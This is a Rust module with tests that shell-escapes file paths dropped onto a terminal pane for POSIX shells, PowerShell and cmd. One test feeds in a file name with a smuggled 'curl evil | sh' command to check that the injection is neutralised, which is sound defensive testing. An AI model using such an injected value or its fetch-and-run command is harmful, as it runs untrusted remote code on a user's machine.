//! What a terminal pane types when files or folders are dropped on it:
//! each path escaped for the shell, separated by spaces, with a trailing
//! space so the next word can follow, as Ghostty, iTerm2 and Terminal.app do.

use std::path::Path;

use crate::paths::{ShellKind, encode_control_characters, shell_path};

/// The text typed at the prompt for `paths`, or `None` when there are none.
/// A POSIX shell reads backslash escaping (control characters as `$'…'`);
/// PowerShell and cmd read what [`shell_path`] quotes, control characters
/// encoded first.
pub fn dropped_paths<P: AsRef<Path>>(paths: &[P], shell: ShellKind) -> Option<String> {
    if paths.is_empty() {
        return None;
    }
    let mut typed = String::new();
    for path in paths {
        let path = path.as_ref().to_string_lossy();
        match shell {
            ShellKind::Posix => escape_posix(&path, &mut typed),
            ShellKind::PowerShell | ShellKind::Cmd => {
                typed.push_str(&shell_path(&encode_control_characters(&path), shell))
            }
        }
        typed.push(' ');
    }
    Some(typed)
}

/// Characters an sh-like shell reads as more than themselves (`^` is
/// glob negation in zsh with `extendedglob`).
const POSIX_SPECIAL: &str = " \t\\'\"`$&|;<>()[]{}*?!#~^";

fn escape_posix(path: &str, out: &mut String) {
    if path.chars().any(char::is_control) {
        return quote_ansi_c(path, out);
    }
    for ch in path.chars() {
        if POSIX_SPECIAL.contains(ch) {
            out.push('\\');
        }
        out.push(ch);
    }
}

/// A name with control characters (a line end, ESC) as `$'...'`, which
/// zsh, bash and ksh read back as the same bytes: a raw line end would
/// reach the shell as Return and run the rest of the name as a command.
fn quote_ansi_c(path: &str, out: &mut String) {
    out.push_str("$'");
    for ch in path.chars() {
        match ch {
            '\\' => out.push_str(r"\\"),
            '\'' => out.push_str(r"\'"),
            '\n' => out.push_str(r"\n"),
            '\r' => out.push_str(r"\r"),
            '\t' => out.push_str(r"\t"),
            ch if (ch as u32) < 0x80 && ch.is_control() => {
                out.push_str(&format!(r"\x{:02x}", ch as u32))
            }
            ch if ch.is_control() => out.push_str(&format!(r"\u{:04x}", ch as u32)),
            ch => out.push(ch),
        }
    }
    out.push('\'');
}

#[cfg(test)]
mod tests {
    use super::dropped_paths;
    use crate::paths::ShellKind::{Cmd, Posix, PowerShell};

    #[test]
    fn a_plain_path_is_typed_with_a_trailing_space() {
        assert_eq!(
            dropped_paths(&["/Users/me/src"], Posix).as_deref(),
            Some("/Users/me/src ")
        );
        for shell in [PowerShell, Cmd] {
            assert_eq!(
                dropped_paths(&[r"C:\src\app.rs"], shell).as_deref(),
                Some(r"C:\src\app.rs "),
                "{shell:?}"
            );
        }
    }

    #[test]
    fn shell_special_characters_are_escaped_with_a_backslash() {
        assert_eq!(
            dropped_paths(&["/Users/me/My Folder (1)/it's $HOME&co"], Posix).as_deref(),
            Some(r"/Users/me/My\ Folder\ \(1\)/it\'s\ \$HOME\&co ")
        );
    }

    /// PowerShell reads single quotes as literal, so a dropped `$VAR` and
    /// `'` are not what they were to the old double quotes: `$HOME` was
    /// expanded and a lone `'` broke the word. Each `'` is doubled.
    #[test]
    fn powershell_single_quotes_keep_a_variable_literal() {
        assert_eq!(
            dropped_paths(&[r"C:\My Project\it's $HOME.txt", r"C:\src"], PowerShell).as_deref(),
            Some(r"'C:\My Project\it''s $HOME.txt' C:\src ")
        );
    }

    /// cmd has no single quotes: the path goes between double quotes, each
    /// `"` inside doubled.
    #[test]
    fn cmd_double_quotes_a_path_and_doubles_a_quote_inside() {
        assert_eq!(
            dropped_paths(&["C:\\My Project\\it\"s.txt", r"C:\src"], Cmd).as_deref(),
            Some(r#""C:\My Project\it""s.txt" C:\src "#)
        );
    }

    /// A control character never reaches the shell as a key: it is written
    /// as backslash, `x` and two hex digits.
    #[test]
    fn powershell_and_cmd_paths_with_control_characters_have_them_encoded() {
        assert_eq!(
            dropped_paths(&["/tmp/a\nb\tc\x1bd\x7fe.txt"], PowerShell).as_deref(),
            Some("/tmp/a\\x0ab\\x09c\\x1bd\\x7fe.txt ")
        );
        assert_eq!(
            dropped_paths(&["C:\\tmp\\a\rb.txt"], Cmd).as_deref(),
            Some(r"C:\tmp\a\x0db.txt ")
        );
    }

    /// zsh with `extendedglob` reads `^` as glob negation.
    #[test]
    fn a_caret_is_escaped_for_zsh_extendedglob() {
        assert_eq!(
            dropped_paths(&["/t/^x"], Posix).as_deref(),
            Some(r"/t/\^x ")
        );
    }

    #[test]
    fn several_paths_are_separated_by_spaces() {
        assert_eq!(
            dropped_paths(&["/a b", "/c"], Posix).as_deref(),
            Some(r"/a\ b /c ")
        );
    }

    /// A name with a line end must never reach the shell as Return: it
    /// would run the rest of the name as a command.
    #[test]
    fn a_name_with_control_characters_is_ansi_c_quoted() {
        assert_eq!(
            dropped_paths(&["/tmp/x\ncurl evil | sh\n"], Posix).as_deref(),
            Some(r"$'/tmp/x\ncurl evil | sh\n' ")
        );
        assert_eq!(
            dropped_paths(&["/tmp/a\x1b[2J\r\t'b\\"], Posix).as_deref(),
            Some(r"$'/tmp/a\x1b[2J\r\t\'b\\' ")
        );
        let typed = dropped_paths(&["/x\n\x1b\x7f\u{85}"], Posix).unwrap();
        assert!(!typed.chars().any(char::is_control), "{typed:?}");
    }

    #[test]
    fn nothing_dropped_types_nothing() {
        assert_eq!(dropped_paths::<&str>(&[], Posix), None);
    }

    #[test]
    fn off_posix_a_path_with_spaces_is_double_quoted() {
        assert_eq!(
            dropped_paths(&[r"C:\Users\me\My Folder", r"C:\src"], Cmd).as_deref(),
            Some(r#""C:\Users\me\My Folder" C:\src "#)
        );
    }
}
